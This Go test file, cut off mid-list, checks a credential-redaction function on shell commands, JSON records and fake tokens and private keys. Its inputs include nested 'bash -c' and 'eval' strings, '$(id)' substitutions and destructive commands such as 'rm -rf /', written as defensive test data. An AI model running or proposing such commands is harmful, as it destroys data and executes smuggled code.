func TestOnlyACommandStringIsReadAsANestedShellReadsIt(t *testing.T) {
	for in, want := range map[string]string{
		`curl "https://h/x?password=Abc(123)xyzSECRET&u=1"`:           `curl "https://h/x?password=[redacted]"`,
		`curl 'https://h/x?password=Abc(123)xyzSECRET&u=1' -o out`:    `curl 'https://h/x?password=[redacted]' -o out`,
		`{"c":"curl \"https://h/x?password=Abc(123)xyzSECRET&u=1\""}`: `{"c":"curl \"https://h/x?password=[redacted]\""}`,
		`echo "password=abc|secretTail" && ls`:                        `echo "password=[redacted]" && ls`,
		`echo "token=abc def secret=ghi" ; ls`:                        `echo "token=[redacted]" ; ls`,
		// A value holding a substitution is left whole to the bare shapes,
		// which take it to the substitution.
		`echo "password=Abc(1)xyz$(id)" ; ls`: `echo "password=[redacted]$(id)" ; ls`,
		// A command string is read as its shell reads it.
		`bash -c "password=abc|sh x"`:           `bash -c "password=[redacted] x"`,
		`bash -lc "password=abc|sh x"`:          `bash -lc "password=[redacted] x"`,
		`eval "password=abc|sh x"`:              `eval "password=[redacted] x"`,
		`x; eval 'password=abc|sh x'`:           `x; eval 'password=[redacted] x'`,
		`sh -c 'eval "token=abc|sh x"'`:         `sh -c 'eval "token=[redacted] x"'`,
		`env FOO=1 bash -c "password=abc|sh x"`: `env FOO=1 bash -c "password=[redacted] x"`,
		`/bin/sh -c "password=abc|sh x"`:        `/bin/sh -c "password=[redacted] x"`,
		`su - root -c "password=abc|sh x"`:      `su - root -c "password=[redacted] x"`,
		`sudo -u x zsh -lc 'password=abc|sh x'`: `sudo -u x zsh -lc 'password=[redacted] x'`,
		`/usr/bin/env dash -c "token=abc|sh x"`: `/usr/bin/env dash -c "token=[redacted] x"`,
		`ksh -x -c "token=abc|sh x"`:            `ksh -x -c "token=[redacted] x"`,
		// In a command string a backtick substitution is part of the value's
		// word, taken with it however short the value before it.
		"bash -c \"PASSWORD=abc`x`def|sh x\"":                   "bash -c \"PASSWORD=[redacted] x\"",
		"bash -c \"PASSWORD=abcdefgh`x`ijkl|sh x\"":             "bash -c \"PASSWORD=[redacted] x\"",
		"bash -c 'PASSWORD=ab`id` && ls'":                       "bash -c 'PASSWORD=[redacted] && ls'",
		"bash -c \"TOKEN=a`echo x y`b c\"":                      "bash -c \"TOKEN=[redacted] c\"",
		`{"c":"bash -c \"PASSWORD=abc` + "`x`" + `def|sh x\""}`: `{"c":"bash -c \"PASSWORD=[redacted] x\""}`,
		"bash -c \"eval 'PASSWORD=ab`x y` c'\"":                 "bash -c \"eval 'PASSWORD=[redacted] c'\"",
		// A value the nested reading leaves to the other shapes takes a backtick
		// substitution whole there too, stopping before a `$(`.
		"bash -c \"PASSWORD=ab`x`hunter2xyz$(id) rest\"":   "bash -c \"PASSWORD=[redacted]$(id) rest\"",
		"bash -c $'PASSWORD=ab`x`hunter2xyz rest'":         "bash -c $'PASSWORD=[redacted] rest'",
		"bash -c \"TOKEN=ab`x`hunter2xyzPASSWORD=q rest\"": "bash -c \"TOKEN=[redacted] rest\"",
		// A substitution is not cut at a space inside it, and a short value
		// counts its backticks as bytes.
		"bash -c \"PASSWORD=abcdefgh`x y`z$(id) rest\"": "bash -c \"PASSWORD=[redacted]$(id) rest\"",
		"bash -c \"PASSWORD=ab`x`cd'e f'$(id) rest\"":   "bash -c \"PASSWORD=[redacted]'e f'$(id) rest\"",
		// Nor is it taken past a line break or the end of a JSON string.
		"bash -c $'PASSWORD=abcdefgh`x\ny`z rest'":                     "bash -c $'PASSWORD=[redacted]\ny`z rest'",
		"{\"c\":\"bash -c $'PASSWORD=abcdefgh`x\",\"d\":\"y` rest'\"}": "{\"c\":\"bash -c $'PASSWORD=[redacted]\",\"d\":\"y` rest'\"}",
		// Nor does the value run on past the command string's close.
		"bash -c \"TOKEN=ab`x`cdPASSWORD=q\" ; rm -rf / ; echo \"x\"": "bash -c \"TOKEN=[redacted]\" ; rm -rf / ; echo \"x\"",
		// An escaped backtick, or one in the word's single quote, is a letter.
		"bash -c 'PASSWORD=ab\\`c d'":  "bash -c 'PASSWORD=[redacted] d'",
		"bash -c \"PASSWORD='a`b' c\"": "bash -c \"PASSWORD=[redacted] c\"",
		// The run-on after a backtick is for a bare value read the plain way;
		// a quoted one keeps its closing quote, and one in a command string
		// takes the substitution and stops before a `$(`.
		"PASSWORD=\"abc`x`def\" run":            "PASSWORD=\"[redacted]\" run",
		"PASSWORD='abcdefgh`x`ij' run":          "PASSWORD='[redacted]' run",
		"bash -c \"PASSWORD=abcdefgh`x`$(y)z\"": "bash -c \"PASSWORD=[redacted]$(y)z\"",
		// A quote no shell reads again inside a command string leaves only a
		// substitution its double quote expands.
		`bash -c "curl \"https://h/?token=abcdefgh$(id)ij\" && ls"`: `bash -c "curl \"https://h/?token=[redacted]$(id)ij\" && ls"`,
		`bash -c "curl 'https://h/?token=abcdefgh$(id)ij' && ls"`:   `bash -c "curl 'https://h/?token=[redacted]' && ls"`,
		// An option cluster is a dash and letters, in either case.
		`bash xc "token=abcdefgh|tail x"`: `bash xc "token=[redacted]"`,
		`bash -Lc "token=abcdefgh|sh x"`:  `bash -Lc "token=[redacted] x"`,
		// An option ending in c is a command string's only after a shell.
		`git -c "user.password=Abc(123)xyzSECRET" push`: `git -c "user.password=[redacted]" push`,
		`grep -c "password=Abc(123)xyzSECRET" f`:        `grep -c "password=[redacted]" f`,
		`ps -c "token=Abc(1)secretTail|x"`:              `ps -c "token=[redacted]"`,
		`curl -c "token=Abc(1)secretTail" https://h`:    `curl -c "token=[redacted]" https://h`,
		`bash x ; git -c "password=Abc(1)secretTail"`:   `bash x ; git -c "password=[redacted]"`,
		// Inside a command string a value runs through a pipe, a parenthesis or
		// an angle bracket to its word's end, as main reads it: one may be part
		// of a password. A substitution still ends it.
		`bash -c 'TOKEN=ab(1)cd rm'`:                                                 `bash -c 'TOKEN=[redacted] rm'`,
		`bash -c 'TOKEN=ab(1)cd$(id) rm'`:                                            `bash -c 'TOKEN=[redacted]$(id) rm'`,
		`bash -c 'TOKEN=abcdefgh|cd<x>y rm'`:                                         `bash -c 'TOKEN=[redacted] rm'`,
		`bash -c "eval 'TOKEN=ab|cd x'"`:                                             `bash -c "eval 'TOKEN=[redacted] x'"`,
		`{"c":"bash -c 'TOKEN=ab(1)cd rm'"}`:                                         `{"c":"bash -c 'TOKEN=[redacted] rm'"}`,
		`{"c":"bash -c 'TOKEN=abcPASSWORD=x(1)secretTail rm'"}` + "\n" + `{"c":"x"}`: `{"c":"bash -c 'TOKEN=[redacted] rm'"}` + "\n" + `{"c":"x"}`,
		`{"c":"bash -c 'TOKEN=ab(1)cd$(id) rm'"}` + "\n" + `{"c":"x"}`:               `{"c":"bash -c 'TOKEN=[redacted]$(id) rm'"}` + "\n" + `{"c":"x"}`,
		// A quote inside a command string is that shell's own, read the same way.
		`bash -c "curl 'https://h/x?password=Abc(123)xyzSECRET&u=1' && ls"`: `bash -c "curl 'https://h/x?password=[redacted]' && ls"`,
		`{"c":"sh -c \"curl 'https://h/?token=a(1)secretTail' ; ls\""}`:     `{"c":"sh -c \"curl 'https://h/?token=[redacted]' ; ls\""}`,
	} {
		out := Text(in)
		if out != want || json.Valid([]byte(in)) && !json.Valid([]byte(out)) {
			t.Errorf("%s became %s, want %s", in, out, want)
		}
	}
}

// A long word holding many credential names is read in one pass. Each input
// holds as many names as are read at all, so the bound does not redact it whole;
// the short ones pin that and each shape, and only the frontLoaded inputs,
// which reach the length bound, can show a slow read. A test may not time the
// reading on the real clock, so its allocations bound it instead, at most
// perByte for each byte of input. A slowdown that allocates nothing is out of
// this test's sight; BenchmarkManyNamesInOneWord times the reading on demand.
func TestManyNamesInOneWordRead(t *testing.T) {
	if raceEnabled {
		t.Skip("the plain build counts these reads; the race detector only slows them")
	}
	const perByte = 16
	for _, in := range manyNames() {
		var out string
		if a := testing.AllocsPerRun(1, func() { out = Text(in) }); a > float64(perByte*len(in)) {
			t.Errorf("a %d-byte input made %.0f allocations, over %d per byte", len(in), a, perByte)
		}
		if out == "[redacted]" || out == `"[redacted]"` {
			t.Errorf("a %d-byte input was redacted whole, so its read was not measured", len(in))
		}
	}
}

// A scheme's word ending each of many tokens, its value one long run, is read
// once rather than once per token. The inputs are long enough that reading
// the run again for each token outlasts the test binary's timeout, and
// BenchmarkSchemeWordsEndingTokens times them on demand.
func TestSchemeWordsEndingTokensReadOnce(t *testing.T) {
	for in, want := range schemeWordsEndingTokens() {
		if out := Text(in); out != want {
			t.Errorf("a %d-byte input of tokens ending in a scheme's word became %d bytes, want %d", len(in), len(out), len(want))
		}
	}
}

func BenchmarkSchemeWordsEndingTokens(b *testing.B) {
	ins := schemeWordsEndingTokens()
	for b.Loop() {
		for in := range ins {
			Text(in)
		}
	}
}

func schemeWordsEndingTokens() map[string]string {
	const n = 8192
	return map[string]string{
		strings.Repeat("/sk-aaaaaaaaaaaaaaaaaaaaxtoken%20", n): strings.Repeat("/[redacted:token]%20", n),
		strings.Repeat("%2Cghp_aaaaaaaaaaxbearer%20", n):       strings.Repeat("%2C[redacted:token]%20", n),
	}
}

func BenchmarkManyNamesInOneWord(b *testing.B) {
	ins := manyNames()
	for b.Loop() {
		for _, in := range ins {
			Text(in)
		}
	}
}

func manyNames() []string {
	const n = maxNames
	return []string{
		strings.Repeat("password=abc", n), `{"c":"` + strings.Repeat("password=abc", n) + `"}`,
		strings.Repeat(`password="$(x)"`, n),
		`echo "` + strings.Repeat("password=ab'c", n), `{"c":"echo \"` + strings.Repeat("password=ab'c", n) + `"}`,
		`bash -c "` + strings.Repeat("'password=a'", n) + `"`, `{"c":"bash -c \"` + strings.Repeat("'password=a'", n) + `\""}`,
		strings.Repeat("password=[redacted]", n),
		`sh -c '` + strings.Repeat("password=$", n) + `(x)'`, `echo '` + strings.Repeat(`password=a$"b`, n) + `$(x)'`,
		strings.Repeat(`'token=a"$(x)"'`, n),
		// Just inside every bound, each name closing the nested shell's quote
		// and its word running on to the end of the text: names spread through
		// the text, and as many as the work bound allows at the length bound,
		// all at its front.
		underBounds(`bash -c "echo `, `'password=' `, `"`),
		underBounds(`{"c":"bash -c \"echo `, `'password=' `, `\""}`),
		underBounds(`sh -c 'echo `, `"token=" `, `'`),
		frontLoaded(`sh -c '`, `"token=" `, `"x"`, `'`),
		frontLoaded(`{"c":"sh -c '`, `\"token=\" `, `\"x\"`, `'"}`),
	}
}

// underBounds repeats name maxNames times between head and tail, padding each
// so names times length stays just under maxNamedWork.
func underBounds(head, name, tail string) string {
	pad := (maxNamedWork/maxNames-len(head)-len(tail))/maxNames - len(name)
	return head + strings.Repeat(name+strings.Repeat("x", pad), maxNames) + tail
}

// frontLoaded puts as many names as maxNamedWork allows at maxNamedLen right
// after head, then repeats filler up to just under maxNamedLen before tail.
func frontLoaded(head, name, filler, tail string) string {
	front := head + strings.Repeat(name, maxNamedWork/maxNamedLen)
	return front + strings.Repeat(filler, (maxNamedLen-len(front)-len(tail))/len(filler)) + tail
}

// Text holding a credential name past any of its bounds is redacted whole, and
// stays valid JSON when it was.
func TestTextPastItsBoundsIsRedactedWhole(t *testing.T) {
	names := func(n int) string { return strings.Repeat("password=abcdefgh ", n) }
	long := func(n int) string { return "password=abcdefgh " + strings.Repeat("x", n-len("password=abcdefgh ")) }
	work := func(n, size int) string { return names(n) + strings.Repeat("x", size-len(names(n))) }
	for in, want := range map[string]string{
		names(maxNames + 1):                          "[redacted]",
		`{"c":"` + names(maxNames+1) + `"}`:          `"[redacted]"`,
		long(maxNamedLen + 1):                        "[redacted]",
		`{"c":"` + long(maxNamedLen-7) + `"}`:        `"[redacted]"`,
		names(maxNames):                              strings.Repeat("password=[redacted] ", maxNames),
		long(maxNamedLen):                            "password=[redacted] " + strings.Repeat("x", maxNamedLen-len("password=abcdefgh ")),
		`{"c":"` + long(maxNamedLen-8) + `"}`:        `{"c":"password=[redacted] ` + strings.Repeat("x", maxNamedLen-8-len("password=abcdefgh ")) + `"}`,
		strings.Repeat("x ", maxNamedLen):            strings.Repeat("x ", maxNamedLen),
		"ghp_" + strings.Repeat("a1B2", maxNamedLen): "[redacted:token]",
		// Names times length at the work bound, and one byte past it.
		work(40, maxNamedWork/40):   strings.Repeat("password=[redacted] ", 40) + strings.Repeat("x", maxNamedWork/40-40*len("password=abcdefgh ")),
		work(40, maxNamedWork/40+1): "[redacted]",
	} {
		if got := Text(in); got != want {
			t.Errorf("a %d-byte input became %.60q, want %.60q", len(in), got, want)
		}
	}
}

// A URL-encoded byte before a credential, or a URL-encoded space after its
// keyword, does not shield it.
func TestURLEncodedCredentialsAreRedacted(t *testing.T) {
	long := strings.Repeat("a1B2", 10)
	for _, in := range []string{
		"https://h/?q=x%3Dghp_" + long, "h=Authorization%3A%20Bearer%20" + long, "q=%22sk-" + long + "%22",
	} {
		if out := Text(in); strings.Contains(out, long) {
			t.Errorf("%s became %s", in, out)
		}
	}
	tail := strings.Repeat("Z9y8", 10)
	for _, in := range []string{
		"h=Authorization%3A%20Bearer%20abc%2F" + long, "h=Bearer%20" + long + "%2B" + tail, "Authorization: baſic " + long,
		`{"u":"https:\/\/user:` + long + `@host\/x"}`,
	} {
		out := Text(in)
		if strings.Contains(out, long) || strings.Contains(out, tail) || json.Valid([]byte(in)) && !json.Valid([]byte(out)) {
			t.Errorf("%s became %s", in, out)
		}
	}
}

// A token or scheme value glued to a credential assignment is redacted with
// the name and its `=`, and the name's value is read as its own.
func TestATokenGluedToANameTakesTheNamesValue(t *testing.T) {
	for in, want := range map[string]string{
		`{"c":"echo\nghp_abcdefghijklPASSWORD=hunter2hunter2"}`:  `{"c":"echo\n[redacted:token][redacted]"}`,
		"x%41sk-abcdefghijklmnopqrstPASSWORD=hunter2hunter2":     "x%41[redacted:token][redacted]",
		`{"c":"echo\ntoken password=abcdefghijklmnopqrst|tail"}`: `{"c":"echo\ntoken [redacted][redacted]"}`,
		`echo ghp_abcdefghijklDB_PASSWORD="hunter2 x" run`:       `echo [redacted:token]"[redacted]" run`,
		"Authorization: Bearer PASSWORD=abcdefghijklmnopqrst":    "Authorization: Bearer [redacted][redacted]",
		"echo ghp_abcdefghijklPASSWORD=ab":                       "echo [redacted:token]ab",
		// The scheme's text past the name's `=` is hidden even where the
		// name's reading takes too little of it.
		"Authorization: Bearer aaaaaaaaaaaaaaaaaaaapassword=Xy9": "Authorization: Bearer [redacted][redacted]",
		"Authorization: Bearer AAAAAAAAAAAAAAAAAAAAsecret=a|b":   "Authorization: Bearer [redacted][redacted]",
		// A fixed-length match, or a class stopping at a folded letter,
		// ends inside the name; the name is still read.
		`{"c":"echo\nAKIAQQQQQQQQQQQQPASSWORD=hunter2xyz"}`:        `{"c":"echo\n[redacted:aws-key-id][redacted]"}`,
		`{"c":"echo\nghp_a1B2a1B2a1B2to` + "K" + `en=hunter2xyz"}`: `{"c":"echo\n[redacted:token][redacted]"}`,
		// A match starting inside a name that runs on past a token does not
		// break the name, whose text never shows.
		"x ghp_abcdefghijpasswordSECRETTAIL\u017fghp_zzzzzzzzzzzz=hunter2xyz": "x [redacted:token][redacted]",
		// A URL's password holding a name leaves its host to the name.
		`{"u":"https:\/\/u:token=hunter2@hostpart"}`: `{"u":"https:\/\/u:[redacted][redacted]"}`,
		"https://u:hunter2@host/x":                   "https://u:[redacted]@host/x",
		// An encoded separator is kept, so a name's value runs on through it.
		"TOKEN=Bearer%20a1B2a1B2a1B2a1B2a1B2a1B2|tailSecretPart": "TOKEN=[redacted]",
		// A name whose `=` has no value after it stays part of the token.
		"Authorization: Bearer abcdefghijklmnopqrstuvsecret=":   "Authorization: Bearer [redacted]",
		"Authorization: Bearer abcdefghijklmnopqrstuvsecret=&x": "Authorization: Bearer [redacted]&x",
		// Text no rule cut keeps a name after a placeholder already in it.
		"[redacted:token]PASSWORD=x": "[redacted:token]PASSWORD=x",
	} {
		if out := Text(in); out != want {
			t.Errorf("%s became %s, want %s", in, out, want)
		}
	}
}

// A match that takes a scheme's word, which the scheme rule then never
// sees, still hides the value the word opens.
func TestAMatchTakingASchemeWordHidesItsValue(t *testing.T) {
	for in, want := range map[string]string{
		`\tsk-fghij--oauth2-bearer a1B2a1B2a1B2a1B2a1B2a1B2`:                     `\t[redacted:token] [redacted]`,
		`Bearer AAAAAAAAAAAAA\/Bearer a1B2a1B2a1B2a1B2a1B2a1B2`:                  `Bearer [redacted] [redacted]`,
		"Bearer%20word=--oauth2-bearer a1B2a1B2a1B2a1B2a1B2a1B2":                 "Bearer%20[redacted] [redacted]",
		`{"c":"echo\nghp_abcdefghij-bearer a1B2a1B2a1B2a1B2a1B2a1B2"}`:           `{"c":"echo\n[redacted:token] [redacted]"}`,
		"x%41AIzaabcdefghijklmnopqrstuvwxyzABCD-bearer a1B2a1B2a1B2a1B2a1B2a1B2": "x%41[redacted:token]er [redacted]",
		"%2Csk-fghijklmn--oauth2-to\u212aen a1B2a1B2a1B2a1B2a1B2a1B2":            "%2C[redacted:token]\u212aen [redacted]",
		"Bearer AAAAAAAAAAAAAA\\/to\u212aen a1B2a1B2a1B2a1B2a1B2a1B2":            "Bearer [redacted] [redacted]",
		"Bearer AAAAAAAAAAAAAAAAAAAA%2CBearer a1B2a1B2a1B2a1B2a1B2a1B2":          "Bearer [redacted] [redacted]",
		`Bearer AAAAAAAAAAAAA\/Bearer%20%20 a1B2a1B2a1B2a1B2a1B2a1B2`:            `Bearer [redacted] [redacted]`,
		// A name inside the value is hidden with it, as the value's reading
		// hides it.
		`\tsk-fghij--oauth2-bearer abcdefghijpassword=a1B2a1B2a1B2a1B2`: `\t[redacted:token] [redacted]`,
		`Bearer xxxpassword=abc\/Bearer a1B2a1B2a1B2a1B2a1B2a1B2`:       `Bearer [redacted][redacted] [redacted]`,
		// A word glued to the text before it opens no value, nor does one
		// followed by too short a value, and a value inside the match is
		// already hidden.
		`\tsk-fghij--oauth2xbearer a1B2a1B2a1B2a1B2a1B2a1B2`:            `\t[redacted:token] a1B2a1B2a1B2a1B2a1B2a1B2`,
		`\tsk-fghij--oauth2-bearer short`:                               `\t[redacted:token] short`,
		"Bearer aaaaaaaaaaaaaaaaaaaa-bearer%20bbbbbbbbbbbbbbbbbbbbbbbb": "Bearer [redacted]",
	} {
		if out := Text(in); out != want {
			t.Errorf("%s became %s, want %s", in, out, want)
		}
	}
}

// The floor reads an output as its input with placeholders standing for
// runs of it, and refuses an output that does not read so, or reads so in
// more than one way, which Text then treats as hiding too little.
func TestHiddenByReadsOutputsAsTheirInput(t *testing.T) {
	for _, c := range []struct {
		in, out, hidden string
		ok              bool
	}{
		{"abc", "abc", "...", true},
		{"abc", "abd", "", false},
		{"a secret b", "a [redacted] b", ".xxxxxxx..", true},
		{"a secret b", "a[redacted] b", ".xxxxxxx..", true},
		{"a secret b", "x [redacted] b", "", false},
		{"a secret b", "a [redacted] c", "", false},
		{"ab", "a[redacted]b[redacted]", "..", true},
		{"ab", "a[redacted]c[redacted]b", "", false},
		{"a b c", "a[redacted]b[redacted]c", ".x.x.", true},
		{"x://u:tokenAIza@h", "x://u:[redacted:[redacted]@h", "......xxxxxxxxx..", true},
		{"a q b q c", "a[redacted]q[redacted]c", "", false},
		{"q q q", "[redacted]q[redacted]", "", false},
	} {
		hidden, ok := hiddenBy(c.in, c.out)
		var b strings.Builder
		for _, h := range hidden {
			b.WriteByte(map[bool]byte{false: '.', true: 'x'}[h])
		}
		if ok != c.ok || ok && b.String() != c.hidden {
			t.Errorf("%q read as %q: %s %v, want %s %v", c.in, c.out, b.String(), ok, c.hidden, c.ok)
		}
	}
}

// Where text Text's own reading keeps also stands earlier in a run only
// that reading hides, the floor cannot tell which copy it kept, and a token
// main hid must not show at the later one.
func TestFloorRefusesAnOutputItCanPlaceTwice(t *testing.T) {
	in := `password="x\" _aaaaaaaaaa q" ` + "-----BEGIN " + "RSA PRIVATE KEY-----" + "\nMIIE\\/ghp_aaaaaaaaaa ghp_bbbbbbbbbbbb"
	out := Text(in)
	at := strings.Index(out, "[redacted:private-key]")
	if at < 0 || strings.Contains(out[at:], "aaaa") {
		t.Errorf("the token after the key shows: %q", out[max(at, 0):])
	}
}

// Where the floor cannot place Text's own reading, what that reading hid stays
// hidden: main's narrower rules leave part of a credential in view, and the
// rest of it no longer reads as one.
func TestAFallbackHidesWhatItsOwnReadingHid(t *testing.T) {
	body := strings.Repeat("a1B2", 9)
	// The words before the second credential also stand inside the first, so
	// the output reads as its input in two ways.
	twice := func(words, credential string) string {
		return `PASSWORD="ab\" ` + words + `cd" ` + words + credential
	}
	const first = `PASSWORD="[redacted]" `
	for in, want := range map[string]string{
		"PASSWD=0000\"\"\"-----BEGIN " + "RSA PRIVATE KEY-----\r" + body + "\r-----END RSA PRIVATE KEY-----0": `PASSWD=[redacted]"[redacted:private-key]0`,
		twice("run ", "-----BEGIN "+"RSA PRIVATE KEY-----\r"+body+"\r-----END RSA PRIVATE KEY----- on"):       first + "run [redacted:private-key] on",
		twice("run ", "AKIAQQQQQQQQQQQQPASSWORD=hunter2xyz on"):                                               first + "run [redacted:aws-key-id] on",
		twice("Authorization: Bearer ", strings.Repeat("A", 20)+"%2Bhunter2xyz on"):                           first + "Authorization: Bearer [redacted] on",
		twice("Authorization: Bearer ", strings.Repeat("A", 20)+"secret=a|hunter2xyz on"):                     first + "Authorization: Bearer [redacted] on",
		// A run hidden right before a placeholder gets none of its own.
		`PASSWORD=PASSWORD="\"PASSWORD=` + " ": `PASSWORD=[redacted]"[redacted]`,
		// More names than the reading's bound: it redacts the text whole, and
		// that answer stays valid JSON.
		`{"c":"` + strings.Repeat("token=", maxNames+1) + ` PASSWORD=ab run cd run AKIAQQQQQQQQQQQQQQQQ x"}`: `"[redacted]"`,
	} {
		if out := Text(in); out != want {
			t.Errorf("%s became %q, want %q", printable(in), out, want)
		}
	}
}

// Text an input writes like a placeholder in another case is the input's,
// not a rule's: a name after it stays, and the floor, which reads only a
// rule's placeholders, still sees the input it was given.
func TestAPlaceholderInAnotherCaseIsText(t *testing.T) {
	if out := text("[REDACTED]password=$X ghp_ccccccccccccTOKEN=abcdefgh"); !strings.HasPrefix(out, "[REDACTED]password=$X ") {
		t.Errorf("the input's own text changed: %q", out)
	}
	in := `password="x\" _aaaaaaaaaa [REDACTED]$X q" ` + "-----BEGIN " + "RSA PRIVATE KEY-----" + "\nMIIE\\/ghp_aaaaaaaaaa [REDACTED]password=$X ghp_ccccccccccccTOKEN=abcdefgh"
	out := Text(in)
	at := strings.Index(out, "[redacted:private-key]")
	if at < 0 || strings.Contains(out[at:], "aaaa") {
		t.Errorf("the token after the key shows: %q", out[max(at, 0):])
	}
}

// A redaction that broke the JSON around it would make a record unreadable.
func TestTextKeepsJSONDelimiters(t *testing.T) {
	in := `{"command":"TOKEN=abcdefghijkl run","n":1}`
	if out := Text(in); out != `{"command":"TOKEN=[redacted] run","n":1}` {
		t.Errorf("%q", out)
	}
}

// A private key is redacted inside a JSON string without swallowing the rest
// of the string, so the record stays readable and what followed the key is
// still judged.
func TestPrivateKeysStayInsideTheirString(t *testing.T) {
	for in, keep := range map[string]string{
		`{"command":"echo -----BEGIN ` + `PRIVATE KEY----- ; gh pr merge 5"}`:                                              "; gh pr merge 5",
		`{"command":"cat <<EOF\n-----BEGIN ` + `RSA PRIVATE KEY-----\nMIIEsecret+/=\n-----END RSA PRIVATE KEY-----\nEOF"}`: `\nEOF"}`,
		`{"command":"-----BEGIN ` + `RSA PRIVATE KEY-----\nMIIEsecret"}`:                                                   `"}`,
		`{"a":"-----BEGIN ` + `EC PRIVATE KEY-----\nMIIEsecret","b":"gh pr merge 5"}`:                                      `"b":"gh pr merge 5"`,
	} {
		out := Text(in)
		if !json.Valid([]byte(out)) || !strings.Contains(out, keep) || strings.Contains(out, "secret") ||
			!strings.Contains(out, "[redacted:private-key]") {
			t.Errorf("%s became %s", in, out)
		}
	}
	raw := "-----BEGIN " + "OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEsecret\n-----END OPENSSH PRIVATE KEY-----\nnext"
	if out := Text(raw); strings.Contains(out, "secret") || !strings.HasSuffix(out, "\nnext") {
		t.Errorf("a key in plain text became %q", out)
	}
}

// A key indented in YAML or a heredoc, or with spaces after its lines, is
// redacted whole.
func TestIndentedPrivateKeysAreRedactedWhole(t *testing.T) {
	for in, keep := range map[string]string{
		"key: |\n  -----BEGIN " + "RSA PRIVATE KEY-----\n  MIIEsecret1\n  abcdsecret2\n  -----END RSA PRIVATE KEY-----\nnext":                         "\nnext",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret1 \nabcdsecret2\t\n-----END RSA PRIVATE KEY-----\nnext":                                      "\nnext",
		`{"content":"key: |\n  -----BEGIN ` + `EC PRIVATE KEY-----\n  MIIEsecret1\n  secret2\n  -----END EC PRIVATE KEY-----\n"}`:                     `\n"}`,
		`{"content":"  -----BEGIN ` + `EC PRIVATE KEY-----\n  MIIEsecret1"}`:                                                                          `"}`,
		`{"k":"-----BEGIN ` + `RSA PRIVATE KEY-----\u000aMIIEsecret1\u000asecret2\u000a-----END RSA PRIVATE KEY-----\u000anext"}`:                     `\u000anext"}`,
		`{"k":"-----BEGIN ` + `RSA PRIVATE KEY-----\u000D\u000AMIIEsecret1\u000d\u000asecret2"}`:                                                      `"}`,
		`{"k":"-----BEGIN ` + `RSA PRIVATE KEY-----\u000dMIIEsecret1\u000dsecret2"}`:                                                                  `"}`,
		`{"k":"-----BEGIN ` + `RSA PRIVATE KEY-----\nMIIEab\/cdsecret\n-----END RSA PRIVATE KEY-----"}`:                                               `"}`,
		"-----BEGIN " + "RSA PRIVATE KEY-----\rMIIEsecret1\rsecret2\r-----END RSA PRIVATE KEY-----\rnext":                                             "\rnext",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nProc-Type: 4,ENCRYPTED\nDEK-Info: AES-128-CBC,AB12\n\nMIIEsecret\n-----END RSA PRIVATE KEY-----\nnext": "\nnext",
		// A dash run may end a body line, or the text.
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIabc-\nsecretbody\n-----END RSA PRIVATE KEY-----\nnext":    "\nnext",
		`{"k":"-----BEGIN ` + `RSA PRIVATE KEY-----\nMIIabc--\nsecretbody\n-----END RSA PRIVATE KEY-----"}`: `"}`,
		"-----BEGIN " + "RSA PRIVATE KEY-----\r\nsecretbody-\r\nsecrettail":                                 "",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nsecretbody-":                                                 "",
		// Or come before an escaped slash.
		`{"k":"-----BEGIN ` + `RSA PRIVATE KEY-----\nMIIabc-\/secretbody\n-----END RSA PRIVATE KEY-----"}`:   `"}`,
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIabc--\\\\/secretbody\n-----END RSA PRIVATE KEY-----\nnext": "\nnext",
		// A key cut off before its END marker is taken with the next one.
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret1\n-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret2\n-----END RSA PRIVATE KEY-----\nnext": "\nnext",
		// A dash run of any length, and a marker line, are part of a key with no
		// END marker.
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret1\n-----secret2\nsecret3":                "",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret1-------Bsecret2":                        "",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret1-----ENsecret2\nsecret3":                "",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret1-----BEGsecret2":                        "",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret1-----\nsecret2":                         "",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret1-----E\nsecret2":                        "",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret1\n-----END CERTIFICATE-----\nsecret2":   "",
		"-----BEGIN " + "RSA PRIVATE KEY-----\nMIIEsecret1\n-----BEGIN CERTIFICATE-----\nsecret2": "",
		`{"k":"-----BEGIN ` + `RSA PRIVATE KEY-----\nMIIEsecret1\n-----secret2"}`:                 `"}`,
		// A key in a JSON document that is itself a JSON string.
		`{"content":"{\n  \"private_key\": \"-----BEGIN ` + `PRIVATE KEY-----\\nMIIEsecret1\\nab\\/secret2\\n-----END PRIVATE KEY-----\\n\"\n}"}`: `\\n\"\n}"}`,
	} {
		out := Text(in)
		if strings.Contains(out, "secret") || !strings.HasSuffix(out, keep) {
			t.Errorf("%q became %q", in, out)
		}
	}
	if out := Text("-----BEGIN " + "RSA PRIVATE KEY-----\nsecretbody-"); out != "[redacted:private-key]" {
		t.Errorf("a dash ending the text was left after the key: %q", out)
	}
	if out := Text(`-----BEGIN ` + `PRIVATE KEY----- gh pr merge 5`); !strings.Contains(out, "gh pr merge 5") {
		t.Errorf("words after a bare marker were taken for the key: %q", out)
	}
}

// A quote right after a name's `=` that closes the quote the name sits in,
// followed by a space or a shell operator, leaves the name no value: what
// follows is command text the floor must see, even when it is a bare word
// that may have been meant as the value.
func TestAQuoteClosingTheNamesStringEndsItsValue(t *testing.T) {
	for _, in := range []string{
		`echo 'PASSWORD=' ; RMRZCMD3; echo 'x'`,
		`echo 'PASSWORD=' hunter2`,
		`echo "PASSWORD=" && rm -rf /tmp/x`,
		`echo "PASSWORD="|rm -rf /tmp/x; echo "y"`,
		`{"c":"echo 'PASSWORD=' ; RMRZCMD3; echo 'x'"}`,
		`{"c":"echo \"PASSWORD=\" && run_this_one"}`,
		`bash -c "echo 'PASSWORD=' ; rm -rf /tmp/x; echo 'y'"`,
		`bash -c 'echo "PASSWORD=" ; rm -rf /tmp/x; echo "y"'`,
		// An escaped quote closes the nested string a name sits in.
		`bash -c "echo \"PASSWORD=\" ; rm -rf /tmp/x"`,
